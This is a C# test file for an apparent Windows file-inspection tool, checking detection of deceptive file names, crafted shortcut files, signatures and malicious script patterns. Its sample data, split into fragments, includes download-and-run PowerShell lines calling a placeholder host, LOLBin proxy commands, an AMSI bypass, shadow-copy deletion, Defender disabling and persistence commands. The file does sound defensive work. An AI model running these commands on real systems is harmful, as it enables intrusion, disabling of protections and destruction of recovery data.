using System.Text;
using Barra.Core;

namespace Barra.Tests;

/// <summary>
/// Every sample here is synthetic and inert. Script samples are assembled from fragments at run time so that
/// neither this source file nor the compiled test assembly contains a contiguous string that an antivirus
/// product would treat as a real script.
/// </summary>
public sealed class InspectorTests
{
    private static readonly IReadOnlySet<string> None = new HashSet<string>();
    private static readonly byte[] Text = "0xBARRA synthetic sample"u8.ToArray();

    [Theory]
    [InlineData("setup.EXE", FileKind.Executable)]
    [InlineData("evil.exe . ", FileKind.Executable)]
    [InlineData("run.ps1", FileKind.Script)]
    [InlineData("open.lnk", FileKind.Shortcut)]
    [InlineData("app.msi", FileKind.Installer)]
    [InlineData("disk.iso", FileKind.Container)]
    [InlineData("notes.txt", FileKind.None)]
    [InlineData("archive", FileKind.None)]
    [InlineData("users.msc", FileKind.Script)]
    [InlineData("vpn.SettingContent-ms", FileKind.Script)]
    [InlineData("fix.diagcab", FileKind.Installer)]
    [InlineData("setup.application", FileKind.Installer)]
    [InlineData("tool.appref-ms", FileKind.Shortcut)]
    [InlineData("desktop.scf", FileKind.Shortcut)]
    [InlineData("docs.library-ms", FileKind.Shortcut)]
    [InlineData("found.search-ms", FileKind.Shortcut)]
    [InlineData("page.html", FileKind.Page)]
    [InlineData("page.HTM", FileKind.Page)]
    public void ExtensionSelectsTheKind(string name, FileKind kind) => Assert.Equal(kind, FileInspector.KindOf(name));

    [Fact]
    public void OrdinaryProgramWithNoOtherEvidenceIsClean()
    {
        bool asked = false;
        var verdict = FileInspector.Inspect(new("tool.exe", Program()), None, None, () => { asked = true; return SignatureState.Unsigned; });
        Assert.Equal(("clean", 0), (verdict.Level, verdict.Score));
        Assert.False(asked, "The signature is only checked when its answer can change the score.");
    }

    [Fact]
    public void ProgramHiddenBehindADocumentNameIsBlocked()
    {
        var verdict = FileInspector.Inspect(new("photo.jpg", Program()), None, None);
        Assert.Equal("block", verdict.Level);
        Assert.Equal(FileKind.Executable, verdict.Kind);
        Assert.Contains(verdict.Findings, f => f.Code == "masquerade");
        Assert.Equal("clean", FileInspector.Inspect(new("photo.jpg", Text), None, None).Level);
    }

    [Theory]
    [InlineData("invoice.pdf.exe", "double-extension", "suspicious")]
    [InlineData("report.docx.lnk", "double-extension", "clean")]
    [InlineData("annual\u202Efdp.exe", "bidi-override", "block")]
    [InlineData("invoice.pdf                                .exe", "padded-extension", "block")]
    [InlineData("invoice.pdf.msc", "double-extension", "suspicious")]
    [InlineData("statement.xlsx.diagcab", "double-extension", "suspicious")]
    [InlineData("offer.docx.application", "double-extension", "suspicious")]
    [InlineData("scan.pdf.settingcontent-ms", "double-extension", "suspicious")]
    [InlineData("invoice.pdf.html", "double-extension", "suspicious")]
    [InlineData("photo.jpg.appref-ms", "double-extension", "clean")]
    public void DeceptiveNamesAreScored(string name, string code, string level)
    {
        var verdict = FileInspector.Inspect(new(name, Text), None, None);
        Assert.Contains(verdict.Findings, f => f.Code == code);
        Assert.Equal(level, verdict.Level);
    }

    // The .dll names are real files that a scan of C:\Windows and C:\Program Files flagged before this rule
    // was limited to types that start on a double-click. The last name carries a right-to-left mark, which is
    // ordinary in Arabic and Hebrew file names.
    [Theory]
    [InlineData("index.min.js")]
    [InlineData("setup-1.2.3.exe")]
    [InlineData("my.tool.ps1")]
    [InlineData("Windows.Data.Pdf.dll")]
    [InlineData("Microsoft.Ceres.DocParsing.FormatHandlers.Docx.dll")]
    [InlineData("تقرير\u200F2026.exe")]
    public void OrdinaryMultiPartNamesAreNotDeceptive(string name) =>
        Assert.Empty(FileInspector.Inspect(new(name, Text), None, None).Findings);

    [Theory]
    [InlineData("index.html", false)]
    [InlineData("report.final.htm", false)]
    [InlineData("invoice.pdf.html", true)]
    [InlineData("invoice\u202Efdp.html", true)]
    [InlineData("users.msc", true)]
    [InlineData("photo.jpg", true)]
    [InlineData("notes.md", false)]
    public void OnlyAWebPageWithADeceptiveNameIsOpened(string name, bool interesting) =>
        Assert.Equal(interesting, FileInspector.Interesting(name));

    [Fact]
    public void AWebPageIsJudgedByItsNameAlone()
    {
        // Downloaded, unsigned, and its text mentions tools: none of that is evidence for a page.
        var body = Encoding.UTF8.GetBytes(Join("<p>", "power", "shell ", "-enc", "odedcommand ", new string('A', 40), "</p>"));
        var page = FileInspector.Inspect(new("invoice.pdf.html", body, ZoneId: 3), None, None);
        Assert.Equal((FileKind.Page, "double-extension"), (page.Kind, Assert.Single(page.Findings).Code));
        Assert.True(FileInspector.NameDeceives(page));
        Assert.False(FileInspector.NameDeceives(FileInspector.Inspect(new("photo.jpg", Program()), None, None)));
    }

    [Fact]
    public void DownloadedConsoleFileIsSuspicious()
    {
        var verdict = FileInspector.Inspect(new("users.msc", Text, ZoneId: 3), None, None, () => SignatureState.Unsigned);
        Assert.Equal(("suspicious", "internet-unsigned"), (verdict.Level, Assert.Single(verdict.Findings).Code));
        Assert.Equal("clean", FileInspector.Inspect(new("users.msc", Text), None, None).Level);
    }

    [Fact]
    public void BrowserJavaScriptIsNotAScriptHostLoader()
    {
        // Regression: 31 of the 40 false positives in a scan of installed software were web scripts like this.
        var web = "var r = new XMLHttpRequest(); r.open('GET', url); task.run(function () { eval(code); });";
        Assert.Empty(FileInspector.Inspect(new("jquery.min.js", Encoding.UTF8.GetBytes(web)), None, None).Findings);

        var host = Join("var h = new ActiveXObject('MSXML2.XML", "HTTP'); h.open('GET', 'http://example.invalid/a', false);",
            " new ActiveXObject('WScript.Sh", "ell').Run(h.responseText);");
        var verdict = FileInspector.Inspect(new("invoice.js", Encoding.UTF8.GetBytes(host)), None, None);
        Assert.Contains(verdict.Findings, f => f.Code == "download-execute");
    }

    [Theory]
    [InlineData(0)]
    [InlineData(1)]
    public void ShortcutArgumentsAreReadAtEitherByteAlignment(int padding)
    {
        var arguments = Join("power", "shell.exe -w hidden -e", "nc ", new string('Q', 40));
        var shortcut = new byte[] { 0x4C, 0, 0, 0, 1, 0x14, 2, 0 }.Concat(new byte[padding])
            .Concat(Encoding.Unicode.GetBytes(arguments)).ToArray();
        var verdict = FileInspector.Inspect(new("Invoice.lnk", shortcut), None, None);
        Assert.Contains(verdict.Findings, f => f.Code == "encoded-command");
        Assert.Equal("block", verdict.Level);
    }

    // A real shortcut stores each string behind a 16-bit length. Lengths 38, 59 and 124 are the characters
    // '&', ';' and '|', which used to cut the program name off from its switches and hide the hidden window.
    [Theory]
    [InlineData(38)]
    [InlineData(40)]
    [InlineData(59)]
    [InlineData(124)]
    [InlineData(38 + 256)]
    public void ShortcutSwitchesAreReadWhateverTheArgumentLength(int length)
    {
        var target = Join(@"..\..\Windows\System32\WindowsPowerShell\v1.0\power", "shell.exe");
        var switches = Join("-w hid", "den -no", "profile -c ");
        var arguments = switches + new string('x', length - switches.Length);
        Assert.Equal(length, arguments.Length);
        var header = new byte[76];
        header[0] = 0x4C;
        header[20] = 0x08 | 0x20 | 0x80; // relative path, arguments, Unicode strings
        byte[] Field(string text) => [(byte)text.Length, (byte)(text.Length >> 8), .. Encoding.Unicode.GetBytes(text)];
        byte[] shortcut = [.. header, .. Field(target), .. Field(arguments)];

        var verdict = FileInspector.Inspect(new("Report.lnk", shortcut), None, None);
        Assert.Contains(verdict.Findings, f => f.Code == "stealth-launch");
        Assert.Contains(verdict.Findings, f => f.Code == "shortcut-interpreter");
        Assert.Equal("suspicious", verdict.Level);
    }

    [Theory]
    [InlineData(new byte[] { 0x4C, 0, 0, 0 })]
    [InlineData(new byte[] { 0x4C, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0xFF, 0xFF, 0xFF, 0xFF })]
    public void TruncatedOrHostileShortcutHeaderIsReadSafely(byte[] start)
    {
        // Every flag set and every length at its maximum, in a file far too short to hold what they promise.
        byte[] shortcut = [.. start, .. Enumerable.Repeat((byte)0xFF, 200)];
        Assert.Equal("clean", FileInspector.Inspect(new("Odd.lnk", shortcut), None, None).Level);
    }

    [Theory]
    [InlineData(SignatureState.Unsigned, "suspicious", 40)]
    [InlineData(SignatureState.Untrusted, "suspicious", 40)]
    [InlineData(SignatureState.Trusted, "clean", 0)]
    [InlineData(SignatureState.Invalid, "block", 100)]
    public void DownloadedProgramDependsOnItsSignature(SignatureState state, string level, int score)
    {
        var verdict = FileInspector.Inspect(new("tool.exe", Program(), ZoneId: 3), None, None, () => state);
        Assert.Equal((level, score), (verdict.Level, verdict.Score));
    }

    [Fact]
    public void PackerSectionAddsToADownload()
    {
        var packed = Program("UPX0", "UPX1");
        Assert.Equal(60, FileInspector.Inspect(new("tool.exe", packed, ZoneId: 3), None, None, () => SignatureState.Unsigned).Score);
        Assert.Equal(20, FileInspector.Inspect(new("tool.exe", packed), None, None, () => SignatureState.Unsigned).Score);
        Assert.Equal(0, FileInspector.Inspect(new("tool.exe", packed), None, None, () => SignatureState.Trusted).Score);
    }

    [Fact]
    public void SignedFeedHashBlocksAndWinsOverTheAllowlist()
    {
        var hash = new string('a', 64);
        var listed = new HashSet<string> { hash };
        var blocked = FileInspector.Inspect(new("tool.exe", Program(), hash), listed, listed);
        Assert.Equal(("block", 100, "feed-hash"), (blocked.Level, blocked.Score, Assert.Single(blocked.Findings).Code));

        var allowed = FileInspector.Inspect(new("invoice.pdf.exe", Text, hash), None, listed);
        Assert.Equal(("clean", "allowlisted"), (allowed.Level, Assert.Single(allowed.Findings).Code));
    }

    public static TheoryData<string, string> ScriptSamples => new()
    {
        { Join("power", "shell -NoP -W Hidden -e", "nc ", new string('Q', 40)), "encoded-command" },
        { Join("power", "shell -NoP -W Hidden -e", "nc ", new string('Q', 40)), "stealth-launch" },
        { Join("po^wer^sh", "ell -e^nc ", new string('Q', 40)), "encoded-command" },
        { Join("I", "EX (New-Object Net.Web", "Client).Downl", "oadString('http://example.invalid/a')"), "download-execute" },
        { Join("$c = New-Object Net.Web", "Client; $c.'Downl'+'oad", "String'('http://example.invalid/a') | i", "ex"), "download-execute" },
        { Join("msh", "ta http://example.invalid/a.hta"), "lolbin-proxy" },
        { Join("cert", "util -urlcache -split -f http://example.invalid/x x.exe"), "lolbin-proxy" },
        { Join("regs", "vr32 /s /n /u /i:http://example.invalid/x.sct scr", "obj.dll"), "lolbin-proxy" },
        { Join("[Ref].Assembly.GetType('System.Management.Automation.Am", "si", "Ut", "ils')"), "amsi-tamper" },
        { Join("vss", "admin delete sha", "dows /all /quiet"), "recovery-tamper" },
        { Join("Set-MpPref", "erence -DisableRealtime", "Monitoring $true"), "defender-tamper" },
        { Join("wm", "ic process call cre", "ate calc.exe"), "remote-exec" },
        { Join("sch", "tasks /cre", "ate /tn updater /tr c:\\x.exe /sc onlogon"), "persistence" }
    };

    [Theory]
    [MemberData(nameof(ScriptSamples))]
    public void ScriptPatternsAreRecognized(string script, string code)
    {
        foreach (var encoding in new[] { Encoding.UTF8, Encoding.Unicode })
        {
            var verdict = FileInspector.Inspect(new("job.ps1", encoding.GetBytes(script)), None, None);
            Assert.Contains(verdict.Findings, f => f.Code == code);
        }
    }

    [Theory]
    [InlineData("@echo off\r\nping -n 1 -w 1 127.0.0.1\r\ncopy a.txt b.txt\r\n", 0)]
    [InlineData("powershell -ExecutionPolicy Bypass -File build.ps1", 15)]
    [InlineData("Invoke-WebRequest https://example.invalid/data.json -OutFile data.json", 15)]
    public void OrdinaryAdministrationStaysClean(string script, int score)
    {
        var verdict = FileInspector.Inspect(new("build.cmd", Encoding.UTF8.GetBytes(script)), None, None);
        Assert.Equal(("clean", score), (verdict.Level, verdict.Score));
    }

    [Fact]
    public void ShortcutToAnInterpreterNeedsMoreEvidenceToBlock()
    {
        var shortcut = new byte[] { 0x4C, 0, 0, 0, 1, 0x14, 2, 0 }.Concat(Encoding.Unicode.GetBytes(@"C:\Windows\System32\cmd.exe")).ToArray();
        var local = FileInspector.Inspect(new("Console.lnk", shortcut), None, None);
        Assert.Equal(("clean", 30), (local.Level, local.Score));
        Assert.Equal("block", FileInspector.Inspect(new("Console.lnk", shortcut, ZoneId: 3), None, None).Level);
        Assert.Equal("suspicious", FileInspector.Inspect(new("Console.lnk", shortcut, Startup: true), None, None).Level);
    }

    [Fact]
    public void InternetShortcutToAFileIsSuspicious()
    {
        var content = Encoding.ASCII.GetBytes("[InternetShortcut]\r\nURL=file://server.invalid/share/update.hta\r\n");
        var verdict = FileInspector.Inspect(new("Statement.url", content), None, None);
        Assert.Equal("suspicious", verdict.Level);
        Assert.Contains(verdict.Findings, f => f.Code == "shortcut-remote-target");
    }

    [Fact]
    public void StartupFolderAddsToAScript()
    {
        var verdict = FileInspector.Inspect(new("update.vbs", Text, Startup: true), None, None);
        Assert.Equal(30, verdict.Score);
        Assert.Contains(verdict.Findings, f => f.Code == "startup-persistence");
    }

    [Theory]
    [InlineData("block", "off", "strict", ShieldAction.None)]
    [InlineData("clean", "enforce", "strict", ShieldAction.None)]
    [InlineData("block", "audit", "strict", ShieldAction.Record)]
    [InlineData("block", "enforce", "basic", ShieldAction.Record)]
    [InlineData("suspicious", "enforce", "balanced", ShieldAction.Record)]
    [InlineData("block", "enforce", "balanced", ShieldAction.Quarantine)]
    [InlineData("suspicious", "enforce", "strict", ShieldAction.Quarantine)]
    public void ModeAndProfileDecideTheAction(string level, string mode, string profile, ShieldAction action)
    {
        var verdict = new Verdict(level, 0, FileKind.Executable, []);
        Assert.Equal(action, ShieldPolicy.Decide(verdict, mode, profile));
    }

    /// <summary>A minimal header that parses as a Windows program. It contains no code.</summary>
    internal static byte[] Program(params string[] sections)
    {
        var image = new byte[0x40 + 24 + sections.Length * 40 + 64];
        image[0] = (byte)'M';
        image[1] = (byte)'Z';
        image[0x3C] = 0x40;
        "PE\0\0"u8.CopyTo(image.AsSpan(0x40));
        image[0x44] = 0x64;
        image[0x45] = 0x86;
        image[0x46] = (byte)sections.Length;
        for (int i = 0; i < sections.Length; i++)
            Encoding.ASCII.GetBytes(sections[i]).CopyTo(image, 0x40 + 24 + i * 40);
        return image;
    }

    private static string Join(params string[] fragments) => string.Concat(fragments);
}
